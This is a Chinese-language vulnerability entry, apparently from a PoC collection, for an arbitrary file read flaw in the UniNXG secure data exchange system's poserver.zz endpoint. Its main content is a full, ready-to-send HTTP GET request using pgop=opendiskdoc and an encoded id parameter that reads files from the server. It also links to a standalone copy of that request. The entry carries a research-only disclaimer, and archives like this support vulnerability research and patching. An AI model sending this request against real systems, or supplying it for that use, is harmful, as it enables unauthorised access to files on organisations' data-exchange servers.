---
title: 联软安渡UniNXG安全数据交换系统 poserver.zz 任意文件读取漏洞
cve: ''
severity: 中危
type: Info-Disclosure
vendor: ''
product: 联软安渡UniNXG安全数据交换系统
published: '2024-05-23'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=750660
biupoc_url: https://poc.biu.life/ti/p-3bcisVT4L_4MPr3wKBfYiwMRiSNDla5LCz9GWrE3aY3crYNGJkglhRvW6RrTsabI8--ALwqAyWG3jNtefLAydt-t4_Nayi6EjHLAUlnrgg3NIXFyUEZLVt0cLJS9t-Ir7xlVN6ytujDg
references: []
---

# 联软安渡UniNXG安全数据交换系统 poserver.zz 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p-3bcisVT4L_4MPr3wKBfYiwMRiSNDla5LCz9GWrE3aY3crYNGJkglhRvW6RrTsabI8--ALwqAyWG3jNtefLAydt-t4_Nayi6EjHLAUlnrgg3NIXFyUEZLVt0cLJS9t-Ir7xlVN6ytujDg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Info-Disclosure
- **影响产品**：联软安渡UniNXG安全数据交换系统
- **收录日期**：2024-05-23
- **PoC 状态**：Public

## 描述

联软安渡UniNXG安全数据交换系统中存在任意文件读取漏洞，此漏洞是由于poserver.zz未充分验证用户输入的数据所导致的。

## PoC

```http
GET /UniExServices/poserver.zz?pgop=opendiskdoc&id=KmcgY3MtK3IpLSRfOXE9YmpkL2orbBdrKztnJCltInIrbDhyP24rOzhjPHI= HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip
Cache-Control: max-age=0
Connection: keep-alive
Sec-Ch-Ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2024/2024_联软安渡uninxg安全数据交换系统-poserver-zz-任意文件读取漏洞.http`](../../pocs/2024/2024_联软安渡uninxg安全数据交换系统-poserver-zz-任意文件读取漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=750660
- 无
